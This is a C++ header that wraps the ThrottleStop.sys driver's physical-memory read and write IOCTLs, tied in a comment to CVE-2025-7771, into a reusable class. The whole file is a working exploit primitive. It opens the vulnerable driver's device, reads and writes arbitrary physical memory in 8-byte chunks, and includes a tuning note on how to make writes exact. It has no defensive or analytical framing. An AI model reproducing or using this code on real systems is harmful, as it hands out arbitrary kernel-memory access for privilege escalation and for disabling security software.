#pragma once
// ThrottleStop.sys phys mem rw (CVE-2025-7771), ioctls only take 8 bytes at a time

#include <windows.h>
#include <winioctl.h>
#include <stdint.h>

namespace pm {

constexpr uint32_t IOCTL_READ_PHYS  = 0x80006498;
constexpr uint32_t IOCTL_WRITE_PHYS = 0x8000649C;

class physmem {
    HANDLE h_ = INVALID_HANDLE_VALUE;
    uint64_t ram_max_ = 0;

    bool in_ram(uint64_t pa) const { return pa < ram_max_; }

    bool read8(uint64_t pa, void* out, uint32_t sz) {
        if (!in_ram(pa)) { memset(out, 0, sz); return false; }
        DWORD ret = 0;
        return DeviceIoControl(h_, IOCTL_READ_PHYS, &pa, 8, out, sz, &ret, nullptr) && ret == sz;
    }
    bool write8(uint64_t pa, const void* in, uint32_t sz) {
        if (!in_ram(pa) || sz == 0 || sz > 8) return false;
        uint8_t buf[16] = {};
        *reinterpret_cast<uint64_t*>(buf) = pa;
        memcpy(buf + 8, in, sz);
        DWORD ret = 0;
        // must pass the real size here, sending 16 makes the driver always write 8 bytes
        return DeviceIoControl(h_, IOCTL_WRITE_PHYS, buf, 8 + sz, nullptr, 0, &ret, nullptr);
    }

public:
    bool open() {
        h_ = CreateFileW(L"\\\\.\\ThrottleStop", GENERIC_READ | GENERIC_WRITE,
                         0, nullptr, OPEN_EXISTING, FILE_ATTRIBUTE_NORMAL, nullptr);
        if (h_ == INVALID_HANDLE_VALUE) return false;
        unsigned long long kb = 0;
        GetPhysicallyInstalledSystemMemory(&kb);
        ram_max_ = kb * 1024ULL;
        return true;
    }
    void close() {
        if (h_ != INVALID_HANDLE_VALUE) CloseHandle(h_);
        h_ = INVALID_HANDLE_VALUE;
    }
    ~physmem() { close(); }

    bool read(uint64_t pa, void* out, size_t size) {
        uint8_t* p = static_cast<uint8_t*>(out);
        for (size_t off = 0; off < size; off += 8) {
            uint32_t chunk = (uint32_t)((size - off) < 8 ? (size - off) : 8);
            if (!read8(pa + off, p + off, chunk)) return false;
        }
        return true;
    }
    bool write(uint64_t pa, const void* in, size_t size) {
        const uint8_t* p = static_cast<const uint8_t*>(in);
        for (size_t off = 0; off < size; off += 8) {
            uint32_t chunk = (uint32_t)((size - off) < 8 ? (size - off) : 8);
            if (!write8(pa + off, p + off, chunk)) return false;
        }
        return true;
    }
    template <typename T> T read(uint64_t pa) { T v{}; read(pa, &v, sizeof(T)); return v; }
    template <typename T> bool write(uint64_t pa, const T& v) { return write(pa, &v, sizeof(T)); }
};

} // namespace pm
